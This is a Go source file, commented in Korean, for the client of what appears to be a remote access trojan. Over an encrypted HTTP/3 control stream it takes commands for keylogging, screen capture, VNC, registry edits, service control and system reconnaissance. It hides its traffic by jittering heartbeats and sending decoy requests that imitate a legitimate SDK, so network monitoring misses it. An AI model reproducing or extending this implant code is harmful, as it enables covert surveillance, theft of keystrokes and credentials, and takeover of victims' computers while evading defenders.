package main

import (
	"context"
	"fmt"
	"io"
	"log"
	"net/http"
	"sync"
	"time"

	"rhkwp/protocol"
)

const (
	heartbeatInterval = 25 * time.Second
)

type client struct {
	mu     sync.RWMutex
	wmu    sync.Mutex // 제어 스트림 쓰기 직렬화 (dispatch·beatLoop·keylog 동시 send)
	cipher *protocol.Cipher
	h3     *protocol.H3Conn
	ctl    protocol.Bidi
	mask   protocol.Mask
	sid    uint16
}

func (c *client) getSession() (uint16, *protocol.Cipher) {
	c.mu.RLock()
	defer c.mu.RUnlock()
	return c.sid, c.cipher
}

func (c *client) setSession(sid uint16, ciph *protocol.Cipher) {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.sid = sid
	c.cipher = ciph
}

// transport: 재접속 경합을 피하려고 h3 연결과 세션키를 mu 아래에서 함께 스냅샷한다.
func (c *client) transport() (*protocol.H3Conn, *protocol.Cipher) {
	c.mu.RLock()
	defer c.mu.RUnlock()
	return c.h3, c.cipher
}

// disconnect: 닫힌 연결/스트림을 가리키는 필드를 지워, 진행 중인
// shoot/serveVNC/dispatch 고루틴이 닫힌 핸들을 스냅샷하지 못하게 한다.
func (c *client) disconnect() {
	c.mu.Lock()
	c.h3 = nil
	c.ctl = nil
	c.mu.Unlock()
}

// send: 메시지를 프레이밍해 제어 스트림에 쓴다. dispatch/beatLoop/keylog가
// 동시에 호출하므로 스트림 Write는 wmu로 직렬화한다 (서버 h3Writer 패턴).
// 재접속이 cipher/ctl을 갈아끼우므로 둘을 mu 아래에서 함께 스냅샷한다.
func (c *client) send(m *protocol.Msg) error {
	c.mu.RLock()
	ciph := c.cipher
	ctl := c.ctl
	c.mu.RUnlock()
	if ciph == nil || ctl == nil {
		return nil
	}
	c.wmu.Lock()
	defer c.wmu.Unlock()
	return protocol.WriteMsg(ctl, ciph, m, c.mask.Pad())
}

// beatLoop: 세션 유지 하트비트. 셰이핑 고정 간격 노출을 피하려고 mask.Jitter()를 섞는다.
// 병적인 -mask 오버라이드(음수 Jitter)가 time.NewTimer 패닉을 일으키지 않도록 하한을 둔다.
func (c *client) beatLoop(stop <-chan struct{}) {
	for {
		d := heartbeatInterval + c.mask.Jitter()
		if d < time.Second {
			d = time.Second
		}
		t := time.NewTimer(d)
		select {
		case <-stop:
			t.Stop()
			return
		case <-t.C:
			sid, _ := c.getSession()
			if err := c.send(&protocol.Msg{T: protocol.TBeat, SID: sessionHex(sid)}); err != nil {
				log.Printf("heartbeat: %v", err)
			}
		}
	}
}

// junkTrain: 세션 시작을 흐린다 — 실제 SDK가 하는 것처럼 설정/정적 자산 요청 몇 건을
// 랜덤 지연으로 보낸다 (스펙 §7 정크 트레인 Jc/Jmin/Jmax). 실패는 치명적이지 않아
// 로그만 남기고 계속한다.
func (c *client) junkTrain(ctx context.Context) {
	for i := 0; i < c.mask.Junk; i++ {
		select {
		case <-ctx.Done():
			return
		case <-time.After(c.mask.Jitter()):
		}
		var (
			resp *http.Response
			err  error
		)
		if i%2 == 1 {
			// 정적 자산 요청은 실제 SDK/부트스트랩 동작과 같은 모양 (GET)
			resp, err = c.h3.Get(ctx, "/static/app.js")
		} else {
			resp, err = c.h3.Post(ctx, "/v1/config", nil)
		}
		if err != nil {
			log.Printf("junk %d: %v", i, err)
			continue
		}
		_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 1<<20))
		_ = resp.Body.Close()
	}
}

func (c *client) loop() error {
	c.mu.RLock()
	ciph := c.cipher
	ctl := c.ctl
	c.mu.RUnlock()
	if ciph == nil || ctl == nil {
		return fmt.Errorf("session cipher missing")
	}
	for {
		m, err := protocol.ReadMsg(ctl, ciph)
		if err != nil {
			return err
		}
		switch m.T {
		case protocol.TReq:
			go c.dispatch(m)
		case protocol.TInp:
			handleInput(m)
		case protocol.TBeat:
			// 서버 ack: 키핑은 beatLoop가 담당
		}
	}
}

func (c *client) dispatch(m *protocol.Msg) {
	ok, data := c.handle(m)
	res := m.Res(m.ID, ok, data)
	sid, _ := c.getSession()
	res.SID = sessionHex(sid)
	if err := c.send(res); err != nil {
		log.Printf("res %s: %v", m.Cmd(), err)
	}
}

func sessionHex(sid uint16) string {
	const hexd = "0123456789abcdef"
	return string([]byte{hexd[sid>>12&0xf], hexd[sid>>8&0xf], hexd[sid>>4&0xf], hexd[sid&0xf]})
}

func (c *client) handle(m *protocol.Msg) (bool, any) {
	switch m.Cmd() {
	case protocol.CmdSysinfo:
		return cmdSysinfo(m.Args())
	case protocol.CmdProcs:
		return cmdProcs(m.Args())
	case protocol.CmdCapture:
		go c.shoot()
		return true, nil
	case protocol.CmdWall:
		return cmdWall(m.Args())
	case protocol.CmdHost:
		return cmdHost(m.Args())
	case protocol.CmdRegRead:
		return cmdRegRead(m.Args())
	case protocol.CmdRegWrite:
		return cmdRegWrite(m.Args())
	case protocol.CmdSvcs:
		return cmdSvcs(m.Args())
	case protocol.CmdSvcCtl:
		return cmdSvcCtl(m.Args())
	case protocol.CmdVNC:
		go c.serveVNC()
		return true, nil
	case protocol.CmdKeylog:
		return c.keylog(m.Args())
	}
	return false, map[string]string{"err": "unknown command"}
}
